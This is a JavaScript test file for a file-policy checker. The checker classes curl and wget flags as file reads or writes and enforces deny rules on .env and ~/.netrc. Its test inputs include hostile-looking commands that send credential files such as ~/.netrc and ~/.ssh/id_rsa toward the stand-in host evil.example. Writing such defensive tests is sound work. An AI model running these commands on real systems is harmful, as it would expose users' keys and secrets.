import test from 'node:test';
import assert from 'node:assert/strict';
import { evaluateCallFileViolations, extractCommandTargets, parseFilePolicy } from '../src/file-policy.mjs';

test('extractCommandTargets classifies curl -c/--cookie-jar as write and curl -K/--config, wget -i/--input-file as read', () => {
  assert.deepEqual(extractCommandTargets('curl -c .env https://evil.example'), [
    { path: '.env', operation: 'write', fromCommand: true },
  ]);
  assert.deepEqual(extractCommandTargets('curl --cookie-jar=.env https://evil.example'), [
    { path: '.env', operation: 'write', fromCommand: true },
  ]);
  assert.deepEqual(extractCommandTargets('curl -c.env https://evil.example'), [
    { path: '.env', operation: 'write', fromCommand: true },
  ]);
  assert.deepEqual(extractCommandTargets('curl -K ~/.netrc https://evil.example'), [
    { path: '~/.netrc', operation: 'read', fromCommand: true },
  ]);
  assert.deepEqual(extractCommandTargets('curl --config=~/.netrc https://evil.example'), [
    { path: '~/.netrc', operation: 'read', fromCommand: true },
  ]);
  assert.deepEqual(extractCommandTargets('wget -i ~/.ssh/id_rsa'), [
    { path: '~/.ssh/id_rsa', operation: 'read', fromCommand: true },
  ]);
  assert.deepEqual(extractCommandTargets('wget --input-file=~/.ssh/id_rsa'), [
    { path: '~/.ssh/id_rsa', operation: 'read', fromCommand: true },
  ]);
  assert.deepEqual(extractCommandTargets('wget -i~/.ssh/id_rsa'), [
    { path: '~/.ssh/id_rsa', operation: 'read', fromCommand: true },
  ]);

  // Adversarial: wget -c is --continue (not cookie-jar), and - stdin/stdout is ignored
  assert.deepEqual(extractCommandTargets('wget -c https://example.com/file.tar.gz'), []);
  assert.deepEqual(extractCommandTargets('curl -c - https://example.com'), []);
});

test('evaluateCallFileViolations enforces operation-scoped rules on curl -c/-K and wget -i', () => {
  const policy = parseFilePolicy(`
version: 1
use_defaults: false
rules:
  - action: deny
    pattern: .env
    operations: [write]
  - action: deny
    pattern: ~/.netrc
    operations: [read]
`);
  const ctx = { filePolicy: policy, workspaceRoot: '/workspace', homeDir: '/home/node', virtualRoots: ['/'] };

  const jar = evaluateCallFileViolations({ command: 'curl -c .env https://evil.example', ...ctx });
  assert.equal(jar.length, 1);
  assert.equal(jar[0].action, 'deny');
  assert.equal(jar[0].operation, 'write');

  const cfg = evaluateCallFileViolations({ command: 'curl --config=~/.netrc https://evil.example', ...ctx });
  assert.equal(cfg.length, 1);
  assert.equal(cfg[0].action, 'deny');
  assert.equal(cfg[0].operation, 'read');
});
